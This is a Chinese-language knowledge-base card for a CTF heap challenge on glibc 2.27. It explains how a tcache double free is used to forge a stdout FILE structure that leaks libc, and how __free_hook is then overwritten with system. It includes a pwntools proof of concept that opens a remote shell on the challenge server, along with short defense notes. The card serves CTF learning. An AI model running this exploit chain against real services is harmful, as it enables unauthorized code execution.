---
id: ctf-pwn-glibc227-tcache-dup-stdout-leak-freehook-system
title: glibc 2.27 tcache double free → 借 bss 中的 _IO_2_1_stdout_ 地址写伪 FILE flags 0xfbad1880 泄 libc → tcache dup 改 __free_hook 为 system
type: scenario
domain: ctf
path: ctf/pwn
technique: glibc227-tcache-dup-stdout-leak-freehook
tags:
- ctf
- pwn
- heap
- tcache
- double-free
- stdout-leak
- free-hook
- glibc-2.27
cve: []
severity: medium
confidence: medium
status: verified
created: '2026-12-15'
updated: '2026-12-15'
verification:
  verified_by: V1301
  verified_at: '2026-12-15T11:12:15+08:00'
  notes: 已对照原文核对；原文思路（bss 中有 _IO_2_1_stdout_ 地址、tcache dup malloc 2 everywhere、0xfbad1880 伪 FILE 泄 libc 0x3eb780、free_hook=system）与 PoC 一致，图 22 为 getshell 后回显 flag；dedup 最高 likely_duplicate 为 binary-pwn-heap-tcache-tear-bss-fake-large-unsorted-leak-freehook(0.9424，假 large 块进 unsorted 泄 libc)，本卡泄漏手段为 stdout 伪 FILE，差异理由成立；非组件类无版本字段（glibc2.27 为题目环境）。
url: /docs/ctf/pwn/ctf-pwn-glibc227-tcache-dup-stdout-leak-freehook-system/
draft: false
kb_aliases:
- Babytcache
- tcache double free
- malloc 2 everywhere
- 0xfbad1880 stdout leak
- free_hook system
- glibc 2.27 tcache dup
---

## 一句话结论

glibc 2.27 的 tcache 无 key 校验，程序若可任意 `free` 同一 chunk（double free），就能反复拿到同一 chunk（malloc 2 everywhere）：先把 tcache fd 投毒到程序 bss 中存放的 `_IO_2_1_stdout_` 相关地址并写入 `p64(0xfbad1880)...` 的伪 FILE 触发 6 字节输出泄漏 libc，再第二次 double free 把 `__free_hook` 改成 `system`，free 掉内容为 `/bin/sh` 的 chunk 即 getshell。

## 原理

- **tcache double free**：glibc 2.27 的 tcache 链 `e->next` 无 safe-linking/无 key 检查，连续 `free` 同一 chunk 两次会在 tcache 链中形成自环（同一 chunk 出现两次），之后两次 `malloc` 返回同一地址 → 可在第一次 malloc 时写其 fd 到下个目标，实现「任意地址分配」。
- **leak libc**：题目 bss 中给出/存有 `_IO_2_1_stdout_` 的地址（非 PIE 下地址固定可用）；把 tcache fd 投毒过去、malloc 到该处后写 `p64(0xfbad1880) + p64(0)*3 + '\x20\n'`（伪 FILE：flags 置 0xfbad1880、调整 write_base/write_ptr 使其认为有未输出数据），程序后续输出即从 stdout 结构里带出 libc 地址（6 字节），减已知 offset（本例 0x3eb780）得 libc_base。
- **get shell**：再 double free 一次，把 fd 投毒到 `__free_hook`，连续两次 malloc 写到 `__free_hook` 后写入 `system`；准备一个内容为 `/bin/sh\x00` 的 chunk，`free` 它 → 触发 `__free_hook`(system)("/bin/sh")。
- 前提：libc 2.27（`__free_hook` 仍有效、tcache 无 key）；程序没有 PIE（地址 0x602020 之类固定）/或已给出 bss 地址。

## 触发条件

- 菜单堆题：可 add(size, content) / delete(index)，可对同一 index 连续 free（无 in-use 校验）。
- libc 为 2.27（或 tcache 无 key 校验版本）。
- 程序 bss 有与 `_IO_2_1_stdout_` 相关的固定地址可利用，或已知 libc 基址。

## 利用步骤

1. 解析漏洞：delete 不检查索引是否已 free → double free。
2. `add(0x100,'a')` ×3；`delete(0); delete(0)` 形成 tcache dup。
3. `add(0x100, p64(0x602020))` ×2（写 fd 到目标），再 `add(0x100,'')` 消费后续；随后一次 malloc 落到 0x602020。
4. 写入伪 FILE：`p64(0xfbad1880) + p64(0)*3 + b'\x20\n'`；`recv(6)` 取泄漏，`libc_base = u64(leak.ljust(8,b'\0')) - 0x3eb780`。
5. 计算 `free_hook`、`system`；再 double free：`add(0x10, '/bin/sh\x00')` 记 index 7；`add(0x20,'')` index 8；`delete(8); delete(8)`；`add(0x20, p64(free_hook))` ×2；`add(0x20, p64(system))`；`delete(7)` 触发 system('/bin/sh')。

## PoC

```python
from pwn import *
libc = ELF('./libc.so')
sh = remote(HOST, PORT)

# 1) tcache dup -> 投毒到 bss 0x602020 写伪 stdout 结构泄漏 libc
add(0x100, 'a\n') × 3; delete(0); delete(0)
add(0x100, p64(0x602020) + '\n'); add(0x100, p64(0x602020) + '\n'); add(0x100, '\n')
add2(0x100, p64(0xfbad1880) + p64(0)*3 + '\x20\n')
libc_base = u64(sh.recv(6) + '\x00\x00') - 0x3eb780
free_hook = libc_base + libc.symbols['__free_hook']
system    = libc_base + libc.symbols['system']

# 2) 再 dup 一次打 __free_hook = system
add(0x10, '/bin/sh\x00\n')          # index 7
add(0x20, '\n')                      # index 8
delete(8); delete(8)
add(0x20, p64(free_hook) + '\n'); add(0x20, p64(free_hook) + '\n')
add(0x20, p64(system) + '\n')
delete(7)
sh.interactive()
```

## 变体与关联

- 变体：无 bss stdout 地址时先用 unsorted bin 泄 main_arena；free_hook 在 glibc 2.34+ 已移除，改打 `__malloc_hook`（≤2.33）/FSOP/exit_funcs。
- 关联：[[ctf-pwn-menu-uaf-heap-overflow-tcache-poison-freehook-system]]、[[binary-pwn-heap-glibc227-realloc-menu-tcache-fill-unsorted-stdout-partial-overwrite-freehook-onegadget]]（glibc 2.27 stdout 泄漏 + free_hook）、[[ctf-pwn-offbyone-tcache-stdout-leak-mprotect-orw-sandbox]]。
- 边界：tcache 有 key 校验（glibc ≥2.29）时需绕过 key 或走 fastbin dup；有 PIE/已开启 full RELRO 时相应调整目标。

## 检测与防御

- （CTF 型）看到 delete 无 in-use 校验 + glibc 2.27 就走 tcache dup。
- 防御：升级 glibc（2.29+ tcache key/safe-linking）、`__free_hook` 移除（2.34+）；对 free 做 double-free 检测；开启 PIE/RELRO/Canary 全套缓解。
